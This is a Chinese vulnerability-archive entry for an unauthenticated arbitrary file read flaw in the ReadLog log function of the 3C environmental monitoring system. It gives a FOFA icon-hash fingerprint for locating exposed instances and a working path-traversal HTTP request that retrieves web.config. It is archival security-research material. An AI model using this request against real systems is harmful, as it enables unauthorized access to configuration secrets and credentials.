---
title: 3C环境自动监测监控系统ReadLog文件读取漏洞
cve: ''
severity: 中危
type: 任意文件读取
vendor: ''
product: 3C环境自动监测监控系统
published: '2024-08-07'
poc: Public
language: http
source: https://isecurity.huawei.com/security/wiki/ips/detail?threatId=755110
biupoc_url: https://poc.biu.life/ti/3P5N5h7dvWWYzp8aSDeSA1ujv0MI50V3LakLMLUW8k777KPQMlHnt4WiiiWsET_16DNFDOpDrKXhZi0ZXKQanZU8apEhd1L6dwgzp4-mG39OFkmu
references: []
---

# 3C环境自动监测监控系统ReadLog文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3P5N5h7dvWWYzp8aSDeSA1ujv0MI50V3LakLMLUW8k777KPQMlHnt4WiiiWsET_16DNFDOpDrKXhZi0ZXKQanZU8apEhd1L6dwgzp4-mG39OFkmu) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：任意文件读取
- **影响产品**：3C环境自动监测监控系统
- **收录日期**：2024-08-07
- **PoC 状态**：Public

## 描述

3C科技环境自动监测监控系统ReadLog读取报错日志功能点不受访问控制限制，存在任意文件读取漏洞。未经授权的攻击者可以读取服务器上的任意文件,从而获取系统权限和敏感信息。

## PoC

```http
# 3C环境自动监测监控系统ReadLog文件读取漏洞



3C科技环境自动监测监控系统ReadLog读取报错日志功能点不受访问控制限制，存在任意文件读取漏洞。未经授权的攻击者可以读取服务器上的任意文件,从而获取系统权限和敏感信息。 



## fofa



```yaml

icon_hash="-338936081"

```



![image-20240801191240895](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202408011912982.png)



## poc



```yaml

GET /ajax/sys/LogService.ashx?Method=ReadLog&FileName=../web.config HTTP/1.1

Host: 

Accept: text/plain, */*; q=0.01

User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/86.0.4240.198 Safari/537.36

X-Requested-With: XMLHttpRequest

Referer: http:/{{Hostname}}/Sys/Log/FileLogList.aspx

Accept-Encoding: gzip, deflate

Accept-Language: zh-CN,zh;q=0.9

Connection: close

```



![image-20240801191259831](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202408011912877.png)







## 漏洞来源



- https://mp.weixin.qq.com/s/CKJO9RohFllYOSnfdu_7Xw
```

独立文件：[`pocs/2024/2024_3c环境自动监测监控系统readlog文件读取漏洞.http`](../../pocs/2024/2024_3c环境自动监测监控系统readlog文件读取漏洞.http)


## 参考链接

- 来源：https://isecurity.huawei.com/security/wiki/ips/detail?threatId=755110
- 无
